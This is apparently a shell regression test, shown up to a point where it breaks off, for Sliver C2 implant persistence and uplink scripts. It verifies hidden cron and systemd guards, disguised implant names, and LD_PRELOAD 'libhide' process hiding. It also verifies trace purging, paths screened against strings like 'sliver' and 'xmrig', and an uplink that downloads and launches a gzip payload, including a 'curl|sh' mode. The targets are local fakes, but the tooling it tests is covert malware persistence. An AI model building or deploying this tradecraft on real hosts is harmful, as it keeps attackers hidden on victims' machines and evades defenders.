#!/bin/sh
# sliver_persist_test.sh v1.3 — sliver_persist.sh / sliver_uplink.sh 回归（含真 libhide.so 矩阵）
# 必须在**一次性 Linux 容器/机器**里以 root 跑（会改 /etc/cron.d、/etc/systemd/system、/usr/local/lib、/run）
# 用法: sh tests/sliver_persist_test.sh <scripts_dir> [libhide.so 路径]
# 注意（真实宿主）：cron 常驻会每 2 分钟跑 guard 干扰 defer 断言 → 先 systemctl stop cron；
#   /run/systemd/system 已存在时测试结束时不会 rmdir 它（避免把真 systemctl 弄坏）
#   docker run --rm --network none -v $PWD/scripts:/opt/s:ro gcc:10-bullseye sh /opt/s/tests/sliver_persist_test.sh /opt/s /opt/s/tests/libhide.so
set -u
HAD_SYSDIR=0; [ -d /run/systemd/system ] && HAD_SYSDIR=1
D="${1:-$(cd "$(dirname "$0")/.." && pwd)}"
LIBHIDE="${2:-$D/tests/libhide.so}"
S="$D/sliver_persist.sh"
U="$D/sliver_uplink.sh"
BIN=/tmp/.sysupd
NAME=sysupd
TOK=T1
FAIL=0
PASSN=0
SKIPN=0
skip() { SKIPN=$((SKIPN+1)); echo "SKIP $*"; }
chk() { if [ "$2" = "$3" ]; then PASSN=$((PASSN+1)); echo "PASS $1 ($2)"; else echo "FAIL $1 got=$2 want=$3"; FAIL=1; fi; }
# 提前准备 /tmp/lh.so（L 段与 Q5 都要用；原本只在 L 段拷，导致 Q5 永远 SKIP）
prepare_lh() {
    [ -f "$LIBHIDE" ] || return 0
    cp "$LIBHIDE" /tmp/lh.so 2>/dev/null || return 0
    probe() { env LD_PRELOAD=/tmp/lh.so sh -c 'exit 0' 2>&1 | grep -q 'symbol lookup error'; }
    if probe; then
        gcc -shared -fPIC -O2 -o /tmp/lh.so "$D/tests/libhide.c" -ldl 2>/dev/null || rm -f /tmp/lh.so
        probe && rm -f /tmp/lh.so
    fi
}
cnt() {
    n=0
    for p in $(ls /proc 2>/dev/null); do
        case "$p" in ''|*[!0-9]*) continue ;; esac
        t=$(readlink "/proc/$p/exe" 2>/dev/null) || continue
        case "${t##*/}" in .sysupd|".sysupd (deleted)") n=$((n+1)) ;; esac
    done
    echo "$n"
}
killall_imp() {
    for p in $(ls /proc 2>/dev/null); do
        case "$p" in ''|*[!0-9]*) continue ;; esac
        t=$(readlink "/proc/$p/exe" 2>/dev/null) || continue
        case "${t##*/}" in .sysupd|".sysupd (deleted)") kill -9 "$p" 2>/dev/null ;; esac
    done
    sleep 1
}
first_pid() { for q in $(ls /proc 2>/dev/null); do case "$q" in ''|*[!0-9]*) continue ;; esac; t=$(readlink /proc/$q/exe 2>/dev/null); case "${t##*/}" in ".sysupd"|".sysupd (deleted)") echo "$q"; return ;; esac; done; }
G() { echo "/usr/local/lib/.g-$1.sh"; }          # guard path for token
C() { echo "/etc/cron.d/sys-g-$1"; }              # cron path for token

# 假植入体：改 comm 为 "(.sysupd)" 后 pause（还原真实植入体改写 comm 的行为）
cat > /tmp/fakeimp.c <<'CEOF'
#include <stdio.h>
#include <sys/prctl.h>
#include <unistd.h>
int main(){prctl(PR_SET_NAME, "(.sysupd)", 0,0,0); for(;;) pause(); return 0;}
CEOF
gcc -O2 -o /tmp/fakeimp /tmp/fakeimp.c || { echo "gcc failed"; exit 1; }
cp /tmp/fakeimp "$BIN" && chmod 700 "$BIN"
# 一个无害的合法 .so 当 LD_PRELOAD 占位（真实路径 /usr/local/lib/libhide.so 存在，-f 校验才留得下）
printf 'int nullsym;
' > /tmp/null.c
gcc -shared -fPIC -o /tmp/null.so /tmp/null.c
mkdir -p /usr/local/lib && cp /tmp/null.so /usr/local/lib/libhide.so
# 带 ESTABLISHED tcp 连接的假植入体（/tmp/c/.sysupd，exe basename 仍是 .sysupd）
cat > /tmp/fakeconn.c <<'CEOF'
#include <stdio.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
int main(){
    prctl(PR_SET_NAME, "(.sysupd)", 0, 0, 0);
    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(9099);
    a.sin_addr.s_addr = htonl(0x7f000001);
    connect(s, (struct sockaddr *)&a, sizeof(a));
    for(;;) pause();
    return 0;
}
CEOF
gcc -O2 -o /tmp/fakeconn /tmp/fakeconn.c || { echo "gcc fakeconn failed"; exit 1; }
mkdir -p /tmp/c && cp /tmp/fakeconn /tmp/c/.sysupd && chmod 700 /tmp/c/.sysupd
python3 -c "
import socket
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('127.0.0.1', 9099)); s.listen(32)
keep=[]
while True:
    c,_=s.accept(); keep.append(c)
" >/dev/null 2>&1 &
sleep 1

echo "######## T0 =="
chk "persist sh -n" "$(sh -n "$S" && echo ok)" ok
chk "uplink sh -n" "$(sh -n "$U" && echo ok)" ok
chk "initial cnt" "$(cnt)" 0

echo "######## T1 persist: cron/no-systemd 路径 =="
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "after install cnt" "$(cnt)" 1
chk "guard file exists" "$([ -x "$(G $TOK)" ] && echo yes)" yes
chk "cron file exists" "$([ -f "$(C $TOK)" ] && echo yes)" yes
chk "cron line has guard+bypass" "$(grep -c "LDHIDE_BYPASS=1 /usr/local/lib/.g-$TOK.sh" "$(C $TOK)")" 1
chk "guard has LDHIDE_BYPASS" "$(grep -c 'LDHIDE_BYPASS=1' "$(G $TOK)" | awk '{print ($1>=1)?1:0}')" 1
chk "guard has flock" "$(grep -c 'flock -n 9' "$(G $TOK)")" 1
chk "guard has self bootstrap" "$(grep -c 'exec /bin/sh' "$(G $TOK)")" 1
chk "guard syntax" "$(sh -n "$(G $TOK)" && echo ok)" ok
chk "no hidden substring in cron/guard path" "$(echo "/usr/local/lib/.g-$TOK.sh /etc/cron.d/sys-g-$TOK" | grep -cE 'sysupd|adaptix|sliver|libhide|xmrig|kdw|poolrelay|stealth_install')" 0

sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "re-install cnt" "$(cnt)" 1

echo "-- 遗留内联 cron / 旧 guard / 旧 unit 清扫"
cat > /etc/cron.d/sysupd-guard-keep <<'CEOF'
*/2 * * * * root pgrep -x .sysupd >/dev/null 2>&1 || (setsid /usr/local/lib/.sysupd >/dev/null 2>&1 &)
CEOF
printf '*/2 * * * * root /usr/local/lib/.sysupd-guard.sh >/dev/null 2>&1\n' > /etc/cron.d/sysupd-guard-OLDTOK
printf '#!/bin/sh\nexit 0\n' > /usr/local/lib/.sysupd-guard.sh
mkdir -p /etc/systemd/system && printf '[Unit]\n' > /etc/systemd/system/sys-sysupd.service
mkdir -p /var/lib/.g-OLDTOK && echo x > /var/lib/.g-OLDTOK/state
echo x > /var/log/.g-OLDTOK.log
: > /run/.g-OLDTOK.lock
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "legacy keep cron gone" "$([ -f /etc/cron.d/sysupd-guard-keep ] && echo yes || echo no)" no
chk "legacy OLDTOK cron gone" "$([ -f /etc/cron.d/sysupd-guard-OLDTOK ] && echo yes || echo no)" no
chk "legacy guard gone" "$([ -f /usr/local/lib/.sysupd-guard.sh ] && echo yes || echo no)" no
chk "legacy unit gone" "$([ -f /etc/systemd/system/sys-sysupd.service ] && echo yes || echo no)" no
chk "new cron kept" "$([ -f "$(C $TOK)" ] && echo yes || echo no)" yes
chk "legacy state dir (.g-OLDTOK) purged" "$([ -d /var/lib/.g-OLDTOK ] && echo yes || echo no)" no
chk "legacy log (.g-OLDTOK.log) purged" "$([ -f /var/log/.g-OLDTOK.log ] && echo yes || echo no)" no
chk "legacy lock (.g-OLDTOK.lock) purged" "$([ -f /run/.g-OLDTOK.lock ] && echo yes || echo no)" no

echo "-- guard 收敛 3 -> 1（无连接：第1/2轮 defer，第3轮回落 min-pid）"
"$BIN" & "$BIN" &
sleep 1
chk "before guard cnt" "$(cnt)" 3
sh "$(G $TOK)"; sleep 0.5
chk "guard r1 defer cnt" "$(cnt)" 3
sh "$(G $TOK)"; sleep 0.5
chk "guard r2 defer cnt" "$(cnt)" 3
sh "$(G $TOK)"; sleep 0.5
chk "guard r3 fallback cnt" "$(cnt)" 1
sh "$(G $TOK)"; sleep 0.5
chk "guard x2 after cnt" "$(cnt)" 1

echo "-- guard 拉起 0 -> 1"
killall_imp
chk "killed cnt" "$(cnt)" 0
sh "$(G $TOK)"; sleep 1
chk "guard start cnt" "$(cnt)" 1

echo "-- 跨路径同一 agent（3 轮兜底）"
cp "$BIN" /usr/local/lib/.sysupd
/usr/local/lib/.sysupd &
sleep 1
chk "two paths cnt" "$(cnt)" 2
sh "$(G $TOK)"; sh "$(G $TOK)"; sh "$(G $TOK)"; sleep 0.5
chk "guard cross-path cnt" "$(cnt)" 1

echo "-- 安装器跨路径判活"
killall_imp
/usr/local/lib/.sysupd &
sleep 1
sh "$S" --bin "$BIN" --token "$TOK" --method cron || FAIL=1
sleep 1
chk "installer sees other-path cnt" "$(cnt)" 1

echo "-- 安装器 flock 互斥"
( exec 8>/run/.g-$TOK.ilock; flock -n 8; sleep 4 ) &
sleep 0.5
out=$(sh "$S" --bin "$BIN" --token "$TOK" --method cron 2>&1)
sleep 4.5
chk "flock busy log" "$(echo "$out" | grep -c 'busy')" 1

echo "-- dry-run"
rm -f "$(C DRY1)"
out=$(sh "$S" --bin "$BIN" --token DRY1 --method cron --dry-run 2>&1)
chk "dry no cron" "$([ -f "$(C DRY1)" ] && echo yes || echo no)" no
chk "dry says dry" "$(echo "$out" | grep -c 'dry:' | awk '{print ($1>=1)?1:0}')" 1
chk "dry cnt unchanged" "$(cnt)" 1

echo "-- uninstall"
sh "$S" --bin "$BIN" --token "$TOK" --method uninstall || FAIL=1
sleep 1
chk "uninstall cnt" "$(cnt)" 0
chk "uninstall guard gone" "$([ -f "$(G $TOK)" ] && echo yes || echo no)" no
chk "uninstall cron gone" "$(ls /etc/cron.d/ 2>/dev/null | grep -c 'sys-g-\|sysupd')" 0
chk "uninstall unit gone" "$([ -f /etc/systemd/system/sys-g-$TOK.service ] && echo yes || echo no)" no
chk "uninstall no .g-* in /var/lib" "$(ls -a /var/lib 2>/dev/null | grep -c '^\.g-')" 0
chk "uninstall no .g-* in /var/log" "$(ls -a /var/log 2>/dev/null | grep -c '^\.g-')" 0
chk "uninstall no .g-* in /run" "$(ls -a /run 2>/dev/null | grep -c '^\.g-')" 0

echo "-- stdin 模式（sh -s / curl|sh）：只对带 #! 的 $0 做 re-exec，不能 exec /bin/sh /bin/sh"
out=$(sh -s -- --bin "$BIN" --token STD --method cron < "$S" 2>&1)
rc=$?
chk "stdin mode rc" "$rc" 0
chk "stdin no syntax error" "$(echo "$out" | grep -c 'Syntax error')" 0
sleep 1
chk "stdin install guard exists" "$([ -x "$(G STD)" ] && echo yes)" yes
chk "stdin cnt 1" "$(cnt)" 1
sh "$S" --bin "$BIN" --token STD --method uninstall >/dev/null 2>&1
sleep 1
chk "stdin uninstall cnt" "$(cnt)" 0

echo "-- legacy 名按 PROC 推（--name 带前导点 .sysupd 时也要删对）"
printf '#!/bin/sh
exit 0
' > /usr/local/lib/.sysupd-guard.sh
mkdir -p /etc/systemd/system && printf '[Unit]
' > /etc/systemd/system/sys-sysupd.service
printf '#!/bin/sh
exit 0
' > /usr/local/lib/..sysupd-guard.sh
printf '[Unit]
' > /etc/systemd/system/sys-.sysupd.service
sh "$S" --bin "$BIN" --name .sysupd --token LEG --method cron >/dev/null 2>&1
sleep 1
chk "legacy guard(.sysupd) gone with --name .sysupd" "$([ -f /usr/local/lib/.sysupd-guard.sh ] && echo yes || echo no)" no
chk "legacy unit(.sysupd) gone with --name .sysupd" "$([ -f /etc/systemd/system/sys-sysupd.service ] && echo yes || echo no)" no
chk "legacy raw guard(..sysupd) gone" "$([ -f /usr/local/lib/..sysupd-guard.sh ] && echo yes || echo no)" no
chk "legacy raw unit(sys-.sysupd) gone" "$([ -f /etc/systemd/system/sys-.sysupd.service ] && echo yes || echo no)" no
sh "$S" --bin "$BIN" --token LEG --method uninstall >/dev/null 2>&1
sleep 1
chk "legacy test cleanup cnt" "$(cnt)" 0

echo "-- LD_PRELOAD 注入（安装会话带 LD_PRELOAD -> guard/unit 显式带下去；植入体不带 LDHIDE_BYPASS）"
sh "$S" --bin "$BIN" --token PL --method cron >/dev/null 2>&1
sleep 1
# 重新用带 LD_PRELOAD 的会话安装（模拟 C2 会话树）
sh "$S" --bin "$BIN" --token PL --method cron --dry-run >/dev/null 2>&1
env LD_PRELOAD=/usr/local/lib/libhide.so sh "$S" --bin "$BIN" --token PL --method cron >/dev/null 2>&1
sleep 1
chk "guard exports LD_PRELOAD" "$(grep -c "export LD_PRELOAD='/usr/local/lib/libhide.so'" "$(G PL)")" 1
killall_imp
env LD_PRELOAD=/usr/local/lib/libhide.so sh "$(G PL)" >/dev/null 2>&1; sleep 1
pid1=$(first_pid)
chk "guard started 1 implant" "$(cnt)" 1
chk "implant environ has NO LDHIDE_BYPASS" "$(tr '\0' '\n' < /proc/$pid1/environ | grep -c '^LDHIDE_BYPASS=')" 0
chk "implant environ keeps LD_PRELOAD" "$(tr '\0' '\n' < /proc/$pid1/environ | grep -c '^LD_PRELOAD=')" 1
sh "$S" --bin "$BIN" --token PL --method uninstall >/dev/null 2>&1
sleep 1
chk "PL cleanup cnt" "$(cnt)" 0

echo "-- 安装会话无 LD_PRELOAD：/etc/environment 兜底 + 安装器直接拉起的第一实例也要带隐藏层"
printf 'PATH=/usr/bin:/bin
LD_PRELOAD=/tmp/null.so
' > /etc/environment
killall_imp
env -u LD_PRELOAD sh "$S" --bin "$BIN" --token NOPL --method cron >/dev/null 2>&1
sleep 1
np=$(first_pid)
chk "NOPL guard exports fallback PRELOAD" "$(grep -c "export LD_PRELOAD='/tmp/null.so'" "$(G NOPL)")" 1
chk "NOPL installer-started implant has LD_PRELOAD" "$(tr '\0' '\n' < /proc/$np/environ 2>/dev/null | grep -c '^LD_PRELOAD=/tmp/null.so')" 1
sh "$S" --bin "$BIN" --token NOPL --method uninstall >/dev/null 2>&1
sleep 1

echo "-- 兜底值失效时丢弃（不让 ld.so 每次往 stderr 喷错）"
printf 'PATH=/usr/bin:/bin
LD_PRELOAD=/nonexistent/libhide.so
' > /etc/environment
killall_imp
out=$(env -u LD_PRELOAD sh "$S" --bin "$BIN" --token BADPL --method cron 2>&1)
sleep 1
chk "BADPL guard drops invalid PRELOAD" "$(grep -c "export LD_PRELOAD='[^']" "$(G BADPL)")" 0
chk "BADPL no ld.so error in install output" "$(echo "$out" | grep -c 'ld.so')" 0
chk "BADPL cnt 1" "$(cnt)" 1
sh "$S" --bin "$BIN" --token BADPL --method uninstall >/dev/null 2>&1
sleep 1
rm -f /etc/environment

echo "######## T2 persist: 伪 systemd 路径（stub systemctl）"
mkdir -p /run/systemd/system /usr/local/bin
cat > /usr/local/bin/systemctl <<'CEOF'
#!/bin/sh
echo "systemctl $*" >> /tmp/systemctl.log
case "$1" in
  restart)
    u="/etc/systemd/system/$2"
    b=$(grep -m1 '^ExecStart=' "$u" 2>/dev/null | cut -d= -f2)
    [ -n "$b" ] && { setsid nohup "$b" >>/tmp/imp.out 2>&1 </dev/null & }
    ;;
esac
exit 0
CEOF
chmod 755 /usr/local/bin/systemctl
"$BIN" & "$BIN" &
sleep 1
chk "T2 pre cnt" "$(cnt)" 2
env LD_PRELOAD=/usr/local/lib/libhide.so sh "$S" --bin "$BIN" --token "$TOK" --method all || FAIL=1
sleep 1
chk "T2 unit file" "$(grep -c '^ExecStart=/tmp/.sysupd' /etc/systemd/system/sys-g-$TOK.service)" 1
chk "T2 unit Environment=LD_PRELOAD" "$(grep -c '^Environment=LD_PRELOAD=/usr/local/lib/libhide.so' /etc/systemd/system/sys-g-$TOK.service)" 1
chk "T2 Restart=always" "$(grep -c '^Restart=always' /etc/systemd/system/sys-g-$TOK.service)" 1
chk "T2 cnt converged" "$(cnt)" 1
chk "T2 no cron written" "$(ls /etc/cron.d/ 2>/dev/null | grep -c 'sys-g-\|sysupd')" 0
chk "T2 guard not written" "$([ -f "$(G $TOK)" ] && echo yes || echo no)" no
sh "$S" --bin "$BIN" --token "$TOK" --method all || FAIL=1
sleep 1
chk "T2 re-install cnt" "$(cnt)" 1
chk "T2 systemctl restart called" "$(grep -c "restart sys-g-$TOK.service" /tmp/systemctl.log)" 2
sh "$S" --bin "$BIN" --token "$TOK" --method uninstall >/dev/null 2>&1
sleep 1
chk "T2 final cnt" "$(cnt)" 0
chk "T2 final no .g-* residue" "$(ls -a /var/lib /var/log /run 2>/dev/null | grep -c '^\.g-')" 0
rm -f /usr/local/bin/systemctl
[ "$HAD_SYSDIR" = 0 ] && rmdir /run/systemd/system 2>/dev/null

echo "######## T3 re-install new token: 旧 sys-g-<old>.service 必须清掉"
mkdir -p /run/systemd/system /usr/local/bin
cat > /usr/local/bin/systemctl <<'CEOF'
#!/bin/sh
echo "systemctl $*" >> /tmp/systemctl.log
case "$1" in
  restart)
    u="/etc/systemd/system/$2"
    b=$(grep -m1 '^ExecStart=' "$u" 2>/dev/null | cut -d= -f2)
    [ -n "$b" ] && { setsid nohup "$b" >>/tmp/imp.out 2>&1 </dev/null & }
    ;;
esac
exit 0
CEOF
chmod 755 /usr/local/bin/systemctl
killall_imp
"$BIN" &
sleep 1
sh "$S" --bin "$BIN" --token T3A --method all >/dev/null 2>&1
sleep 1
chk "T3 unit T3A written" "$([ -f /etc/systemd/system/sys-g-T3A.service ] && echo yes || echo no)" yes
sh "$S" --bin "$BIN" --token T3B --method all >/dev/null 2>&1
sleep 1
chk "T3 old unit T3A removed on re-install" "$([ -f /etc/systemd/system/sys-g-T3A.service ] && echo yes || echo no)" no
chk "T3 new unit T3B exists" "$([ -f /etc/systemd/system/sys-g-T3B.service ] && echo yes || echo no)" yes
chk "T3 only one sys-g unit" "$(ls /etc/systemd/system/ 2>/dev/null | grep -c '^sys-g-')" 1
chk "T3 cnt 1" "$(cnt)" 1
sh "$S" --bin "$BIN" --token T3B --method uninstall >/dev/null 2>&1
sleep 1
killall_imp
chk "T3 final cnt" "$(cnt)" 0
rm -f /usr/local/bin/systemctl
[ "$HAD_SYSDIR" = 0 ] && rmdir /run/systemd/system 2>/dev/null

prepare_lh
echo "######## Q v1.7: 连接感知收敛 / --keep-pid / --reap-now / systemd preserve"
killall_imp
"$BIN" &
sleep 0.3
/tmp/c/.sysupd >/dev/null 2>&1 &
CONNPID=$!
sleep 1
chk "Q1 pre cnt(2)" "$(cnt)" 2
q1out=$(sh "$S" --bin "$BIN" --token Q1 --method cron 2>&1)
sleep 1
chk "Q1 install keeps conn only (cnt=1)" "$(cnt)" 1
chk "Q1 survivor is conn pid" "$(first_pid)" "$CONNPID"
chk "Q1 install log mode=conn" "$(echo "$q1out" | grep -c 'reap mode=conn' | awk '{print ($1>=1)?1:0}')" 1

echo "-- Q2 两 idle 无连接：defer 两轮，第 3 轮 min-pid"
killall_imp
"$BIN" & "$BIN" &
sleep 1
chk "Q2 pre cnt" "$(cnt)" 2
sh "$(G Q1)"; sleep 0.4
chk "Q2 r1 defer" "$(cnt)" 2
sh "$(G Q1)"; sleep 0.4
chk "Q2 r2 defer" "$(cnt)" 2
sh "$(G Q1)"; sleep 0.4
chk "Q2 r3 fallback" "$(cnt)" 1
chk "Q2 guard log connprobe=0" "$(grep -c 'connprobe=0' /var/log/.g-Q1.log.guard 2>/dev/null | awk '{print ($1>=1)?1:0}')" 1

echo "-- Q3 --keep-pid 精确保留"
killall_imp
"$BIN" & K1=$!
"$BIN" & K2=$!
sleep 1
chk "Q3 pre cnt" "$(cnt)" 2
sh "$S" --bin "$BIN" --token Q1 --method cron --keep-pid "$K2" >/dev/null 2>&1
sleep 1
chk "Q3 cnt" "$(cnt)" 1
chk "Q3 kept pid" "$(first_pid)" "$K2"
chk "Q3 guard baked KEEP" "$(grep -c "KEEP='$K2'" "$(G Q1)")" 1

echo "-- Q4 --reap-now 强制老行为"
killall_imp
"$BIN" & "$BIN" &
sleep 1
chk "Q4 pre cnt" "$(cnt)" 2
sh "$S" --bin "$BIN" --token Q1 --method cron --reap-now >/dev/null 2>&1
sleep 1
chk "Q4 reap-now cnt" "$(cnt)" 1

echo "-- Q5 libhide + 连接判据（有 conn 时保 conn 杀 idle）"
if [ -f /tmp/lh.so ]; then
    killall_imp
    "$BIN" &
    sleep 0.3
    env LD_PRELOAD=/tmp/lh.so /tmp/c/.sysupd >/dev/null 2>&1 &
    CP=$!
    sleep 1
    chk "Q5 pre cnt" "$(cnt)" 2
    cp "$S" /tmp/p.sh
    env LD_PRELOAD=/tmp/lh.so sh /tmp/p.sh --bin "$BIN" --token Q2 --method cron >/dev/null 2>&1
    sleep 1
    chk "Q5 cnt" "$(cnt)" 1
    chk "Q5 survivor is conn" "$(first_pid)" "$CP"
    sh /tmp/p.sh --bin "$BIN" --token Q2 --method uninstall >/dev/null 2>&1
    sleep 0.5
else
    skip "Q5 libhide (no /tmp/lh.so)"
fi

echo "-- Q6 systemd 分支：有活连接只 enable 不重启"
mkdir -p /run/systemd/system /usr/local/bin
cat > /usr/local/bin/systemctl <<'CEOF'
#!/bin/sh
echo "systemctl $*" >> /tmp/systemctl.log
case "$1" in
  restart)
    u="/etc/systemd/system/$2"
    b=$(grep -m1 '^ExecStart=' "$u" 2>/dev/null | cut -d= -f2)
    [ -n "$b" ] && { setsid nohup "$b" >>/tmp/imp.out 2>&1 </dev/null & }
    ;;
esac
exit 0
CEOF
chmod 755 /usr/local/bin/systemctl
killall_imp
/tmp/c/.sysupd >/dev/null 2>&1 &
CP2=$!
sleep 1
sh "$S" --bin "$BIN" --token Q3 --method all >/dev/null 2>&1
sleep 1
chk "Q6 preserved cnt" "$(cnt)" 1
chk "Q6 survivor is conn" "$(first_pid)" "$CP2"
chk "Q6 unit written" "$([ -f /etc/systemd/system/sys-g-Q3.service ] && echo yes)" yes
chk "Q6 no restart on preserved" "$(grep -c 'restart sys-g-Q3.service' /tmp/systemctl.log 2>/dev/null || true)" 0
sh "$S" --bin "$BIN" --token Q3 --method uninstall >/dev/null 2>&1
rm -f /usr/local/bin/systemctl
[ "$HAD_SYSDIR" = 0 ] && rmdir /run/systemd/system 2>/dev/null
sleep 0.5
echo "-- Q7 多连接（两条各持 ESTABLISHED）：v1.7 全保护不动手；--keep-pid 裁决"
killall_imp
/tmp/c/.sysupd >/dev/null 2>&1 & CP1=$!
/tmp/c/.sysupd >/dev/null 2>&1 & CP2=$!
sleep 1
chk "Q7 pre cnt" "$(cnt)" 2
q7a=$(sh "$S" --bin "$BIN" --token Q4 --method cron 2>&1)
sleep 0.5
chk "Q7 multi-conn no kill (cnt 2)" "$(cnt)" 2
chk "Q7 installer logged mode=conn" "$(echo "$q7a" | grep -c 'reap mode=conn' | awk '{print ($1>=1)?1:0}')" 1
sh "$(G Q4)" >/dev/null 2>&1; sleep 0.5
chk "Q7 guard keeps both" "$(cnt)" 2
sh "$S" --bin "$BIN" --token Q4 --method cron --keep-pid "$CP2" >/dev/null 2>&1
sleep 0.5
chk "Q7 keep-pid resolves to 1" "$(cnt)" 1
chk "Q7 kept pid is CP2" "$(first_pid)" "$CP2"
sh "$S" --bin "$BIN" --token Q4 --method uninstall >/dev/null 2>&1
sleep 0.5

killall_imp
chk "Q final cnt" "$(cnt)" 0

echo "######## P persist_linux（env -u LDHIDE_BYPASS 静态检查 + dry-run）"
if [ -f "$D/persist_linux.sh" ]; then
    chk "persist_linux sh -n" "$(sh -n "$D/persist_linux.sh" && echo ok)" ok
    chk "persist_linux env -u count>=10" "$(grep -c 'env -u LDHIDE_BYPASS' "$D/persist_linux.sh" | awk '{print ($1>=10)?1:0}')" 1
    chk "persist_linux no bare setsid LAUNCHER" "$(grep -c 'setsid "$LAUNCHER"' "$D/persist_linux.sh")" 0
    chk "persist_linux no bare nohup LAUNCHER" "$(grep -c 'nohup "$LAUNCHER"' "$D/persist_linux.sh")" 0
    chk "persist_linux no bare escaped setsid LAUNCHER" "$(grep -c 'setsid \\"$LAUNCHER\\"' "$D/persist_linux.sh")" 0
    out=$(sh "$D/persist_linux.sh" --dry-run --token PDRY 2>&1)
    rc=$?
    chk "persist_linux dry-run rc" "$rc" 0
    chk "persist_linux dry-run no installer source not found" "$(echo "$out" | grep -c 'installer source not found')" 0
    chk "persist_linux dry-run left no cron" "$(ls /etc/cron.d 2>/dev/null | grep -c 'systemd-timesyncd-helper\|adaptix')" 0
else
    skip "persist_linux (not in $D)"
fi

echo "######## U sliver_uplink"
if command -v python3 >/dev/null 2>&1 && command -v curl >/dev/null 2>&1; then
    mkdir -p /srv
    cp /tmp/fakeimp /srv/raw
    head -c 1100000 /dev/zero >> /srv/raw
    gzip -c /srv/raw > /srv/payload.gz
    ( cd /srv && python3 -m http.server 8001 --bind 127.0.0.1 >/dev/null 2>&1 & )
    sleep 1
    chk "uplink LDHIDE_BYPASS" "$(grep -c 'LDHIDE_BYPASS=1' "$U" | awk '{print ($1>=1)?1:0}')" 1
    chk "uplink bootstrap" "$(grep -c 'exec /bin/sh' "$U")" 1
    rm -f "$BIN" /usr/local/lib/.sysupd
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" --dry-run 2>&1)
    chk "U dry-run" "$(echo "$out" | grep -c 'dry-run')" 1
    chk "U dry no bin" "$([ -f "$BIN" ] && echo yes || echo no)" no
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 1
    chk "U uplink ok" "$(echo "$out" | grep -c 'sliver-up-ok')" 1
    chk "U cnt 1" "$(cnt)" 1
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    chk "U already-running" "$(echo "$out" | grep -c 'already-running')" 1
    sleep 1
    chk "U cnt still 1" "$(cnt)" 1
    cp /tmp/fakeimp /usr/local/lib/.sysupd
    "$BIN" & /usr/local/lib/.sysupd &
    sleep 1
    chk "U pre cnt" "$(cnt)" 3
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 1
    chk "U no-conn defers (cnt stays 3)" "$(cnt)" 3
    chk "U logs connprobe=0" "$(echo "$out" | grep -c 'connprobe=0')" 1
    UKEY=$(printf '%s' .sysupd | md5sum | cut -c1-8)
    ( exec 7>/run/.u-$UKEY.lock; flock -n 7; sleep 3 ) &
    sleep 0.5
    out=$(sh "$U" --url http://127.0.0.1:8001/payload.gz --bin "$BIN" 2>&1)
    sleep 3
    chk "U busy" "$(echo "$out" | grep -c 'busy')" 1
    chk "U cnt unchanged" "$(cnt)" 3
    killall_imp
    chk "U final cnt" "$(cnt)" 0
else
    skip "uplink (no python3/curl)"
fi

echo "######## L libhide 真库矩阵"
prepare_lh
if [ -f /tmp/lh.so ]; then
    rm -f "$BIN" /usr/local/lib/.sysupd
    cp /tmp/fakeimp "$BIN"; chmod 700 "$BIN"
    cp "$S" /tmp/p.sh
    "$BIN" & "$BIN" & "$BIN" &
    sleep 1
    chk "L pre cnt" "$(cnt)" 3
    # 预期先复现盲区：dash + 进程内 export 的 glob 看不到（证明不是脚本逻辑问题）
    blind=$(env LD_PRELOAD=/tmp/lh.so sh -c 'export LDHIDE_BYPASS=1; set -- /proc/[0-9]*/exe; ls -l /proc/[0-9]*/exe 2>/dev/null | grep -c sysupd' 2>/dev/null)
    echo "   (原生 dash glob 计数=$blind，v1.2 就是被它坑死的)"
    # 安装器在 libhide 下（无 bypass 环境）安装
    out=$(env LD_PRELOAD=/tmp/lh.so sh /tmp/p.sh --bin "$BIN" --token LH --method cron 2>&1)
    echo "$out" | sed 's/^/   /'
    sleep 1
    chk "L install guard exists" "$([ -x "$(G LH)" ] && echo yes)" yes
    chk "L install cron exists" "$([ -f "$(C LH)" ] && echo yes)" yes
    chk "L install deferred (no kill without conn)" "$(cnt)" 3
    chk "L guard exports LD_PRELOAD" "$(grep -c "export LD_PRELOAD='/tmp/lh.so'" "$(G LH)")" 1

    # cron 视角：cron 行（LDHIDE_BYPASS=1 guard）在 libhide 下能被 sh 打开并收敛
    killall_imp
    "$BIN" & "$BIN" & "$BIN" &
    sleep 1
    chk "L pre cnt2" "$(cnt)" 3
    env LD_PRELOAD=/tmp/lh.so sh -c "LN=1; exec 2>&1; $(cat "$(C LH)" | sed 's/^\*\/2 \* \* \* \* root //')" >/dev/null 2>&1
    sleep 0.5
    env LD_PRELOAD=/tmp/lh.so sh -c "$(cat "$(C LH)" | sed 's/^\*\/2 \* \* \* \* root //')" >/dev/null 2>&1
    sleep 0.5
    env LD_PRELOAD=/tmp/lh.so sh -c "$(cat "$(C LH)" | sed 's/^\*\/2 \* \* \* \* root //')" >/dev/null 2>&1
    sleep 1
    chk "L cron-line guard converges" "$(cnt)" 1
    # guard 无 LDHIDE_BYPASS 环境（自举重入路径）
    killall_imp
    "$BIN" & "$BIN" &
    sleep 1
    chk "L pre cnt3" "$(cnt)" 2
    env LD_PRELOAD=/tmp/lh.so sh "$(G LH)" >/dev/null 2>&1; sleep 0.3
    env LD_PRELOAD=/tmp/lh.so sh "$(G LH)" >/dev/null 2>&1; sleep 0.3
    env LD_PRELOAD=/tmp/lh.so sh "$(G LH)" >/dev/null 2>&1; sleep 1
    chk "L guard bootstrap converges" "$(cnt)" 1
    # guard 0 -> 1
    killall_imp
    env LD_PRELOAD=/tmp/lh.so sh "$(G LH)" >/dev/null 2>&1; sleep 1
    chk "L guard pull-up" "$(cnt)" 1
    lp=$(first_pid)
